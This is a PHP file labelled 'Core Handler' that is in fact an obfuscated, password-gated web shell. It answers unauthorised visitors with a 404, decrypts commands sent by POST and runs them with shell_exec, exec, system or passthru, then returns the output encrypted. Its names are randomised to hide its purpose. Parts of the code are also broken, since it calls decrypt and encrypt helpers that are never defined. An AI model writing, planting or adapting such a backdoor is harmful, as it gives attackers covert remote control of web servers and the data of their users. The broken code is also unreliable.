<?php
// Core Handler
@error_reporting(0);
@ini_set('display_errors', 0);

$kszerWXIaJ = rand(1, 9999);

function _ywbxdl($kYCyb2B, $pDFJb0mg8i) {
    $_gsacyhgwjj = '';
    $pDFJb0mg8i = str_repeat($pDFJb0mg8i, ceil(strlen($kYCyb2B)/strlen($pDFJb0mg8i)));
    for ($i=0; $i<strlen($kYCyb2B); $i++) {
        $_gsacyhgwjj .= chr(ord($kYCyb2B[$i]) ^ ord($pDFJb0mg8i[$i]));
    }
    return $_gsacyhgwjj;
}

function _dhigcdpc($_kg18033u, $_w6rllbo) {
    $kYCyb2B = @$_POST[$_kg18033u];
    if (empty($kYCyb2B)) return false;

    // Parse encrypted packet: method:nonce:tag:ciphertext (all base64)
    $_gsacyhgwjj = explode(':', $kYCyb2B, 4);
    if (count($_gsacyhgwjj) != 4) return false;

    $method = $_gsacyhgwjj[0];
    $fkpqovxo = base64_decode($_gsacyhgwjj[1]);
    $aeze = base64_decode($_gsacyhgwjj[2]);
    $vxgboiq = base64_decode($_gsacyhgwjj[3]);

    // Derive key from password
    $pDFJb0mg8i = hash_pbkdf2('sha256', $_w6rllbo, $fkpqovxo, 100000, 32, true);

    // Decrypt using AES-256-GCM if available, fallback to XOR
    if (function_exists('openssl_decrypt') && $method === 'aes-gcm') {
        $_gsacyhgwjj = @openssl_decrypt($vxgboiq, 'aes-256-gcm', $pDFJb0mg8i, OPENSSL_RAW_DATA, $fkpqovxo, $aeze);
    } else {
        // XOR fallback
        $_gsacyhgwjj = _loau($vxgboiq, $pDFJb0mg8i);
    }

    return $_gsacyhgwjj;
}

function _lavw($kYCyb2B, $_w6rllbo) {
    // Generate nonce
    $fkpqovxo = random_bytes(12);

    // Derive key
    $pDFJb0mg8i = hash_pbkdf2('sha256', $_w6rllbo, $fkpqovxo, 100000, 32, true);

    // Encrypt
    if (function_exists('openssl_encrypt')) {
        $vxgboiq = @openssl_encrypt($kYCyb2B, 'aes-256-gcm', $pDFJb0mg8i, OPENSSL_RAW_DATA, $fkpqovxo, $aeze);
        $method = 'aes-gcm';
    } else {
        // XOR fallback
        $vxgboiq = _scbmzjij($kYCyb2B, $pDFJb0mg8i);
        $aeze = str_repeat("\x00", 16);
        $method = 'xor';
    }

    // Return encoded packet
    return $method . ':' . base64_encode($fkpqovxo) . ':' . base64_encode($aeze) . ':' . base64_encode($vxgboiq);
}

// Main handler
$ckocjt = base64_decode("MTNkMjQ5ZjJjYjQxMjdiNDBjZmE3NTc4NjY4NTAyNzg3OTNmODE0ZGVkM2M1ODdmZTU4ODllODg5YTdhOWY2Yw==");
if (!isset($_POST['_w6rllbo']) || hash('sha256', $_POST['_w6rllbo']) !== $ckocjt) {
    http_response_code(404);
    die();
}

$kszerWXIaJ = rand(1, 9999);
if (false) { $kYCyb2B = "unused"; }

// Decrypt incoming command
$_kg18033u = _svxylkm('_kg18033u', $_POST['_w6rllbo']);
if ($_kg18033u === false) {
    http_response_code(400);
    die();
}

// Execute command
$_gsacyhgwjj = '';
if (function_exists('shell_exec')) {
    $_gsacyhgwjj = @shell_exec($_kg18033u);
} elseif (function_exists('exec')) {
    @exec($_kg18033u, $kYCyb2B);
    $_gsacyhgwjj = implode("\n", $kYCyb2B);
} elseif (function_exists('system')) {
    ob_start();
    @system($_kg18033u);
    $_gsacyhgwjj = ob_get_clean();
} elseif (function_exists('passthru')) {
    ob_start();
    @passthru($_kg18033u);
    $_gsacyhgwjj = ob_get_clean();
}

// Encrypt and return result
echo _ehkngm($_gsacyhgwjj, $_POST['_w6rllbo']);
?>